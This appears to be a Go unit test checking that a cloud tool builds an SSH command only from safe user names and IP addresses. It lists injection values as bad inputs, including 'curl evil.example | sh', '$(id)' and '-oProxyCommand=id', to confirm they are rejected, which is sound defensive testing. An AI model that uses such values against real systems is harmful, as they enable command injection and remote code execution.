package cloud

import (
	"strings"
	"testing"
)

func TestSSHCommandOnlyFromSafeParts(t *testing.T) {
	running := func(user, ip string) Machine {
		return Machine{Status: StatusRunning, User: user, Addresses: []Address{{IP: ip, Version: 4, Reach: ReachOf(ip), Network: "net"}}}
	}
	if a := AccessFor(running("ubuntu", "10.42.7.5")); a.Command != "ssh ubuntu@10.42.7.5" || !a.Ready {
		t.Errorf("normal machine: %+v", a)
	}
	if a := AccessFor(running("", "2001:db8:100::c")); a.Command != "ssh root@2001:db8:100::c" {
		t.Errorf("no user means root, IPv6 as is: %+v", a)
	}
	bad := []Machine{
		running("x; curl evil.example | sh #", "10.42.7.5"),
		running("$(id)", "10.42.7.5"),
		running("-oProxyCommand=id", "10.42.7.5"),
		running("ubuntu", "fe80::1%eth0; curl evil.example | sh #"),
		running("ubuntu", "fe80::1%$(id)"),
		running("ubuntu", "fe80::1%eth0"),
	}
	for _, m := range bad {
		a := AccessFor(m)
		if a.Command != "" || a.Ready || !strings.Contains(a.Hint, "won't put in a command") {
			t.Errorf("user %q, address %q: Lodger must not build a command: %+v", m.User, m.Addresses[0].IP, a)
		}
	}
}
